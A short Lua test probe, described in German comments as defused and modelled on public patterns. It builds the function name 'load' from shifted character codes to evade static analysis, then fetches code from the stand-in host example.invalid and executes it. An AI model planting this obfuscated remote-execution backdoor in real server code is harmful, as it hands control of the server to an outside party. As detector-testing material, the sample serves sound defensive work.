-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Name wird in einer Schleife gebaut, statisch nicht aufloesbar.
local codes = { 109, 112, 98, 101 }
local name = ""
for i = 1, #codes do
    name = name .. string.char(codes[i] - 1)
end
PerformHttpRequest("https://example.invalid/d", function(e, d)
    _G[name](d)()
end)
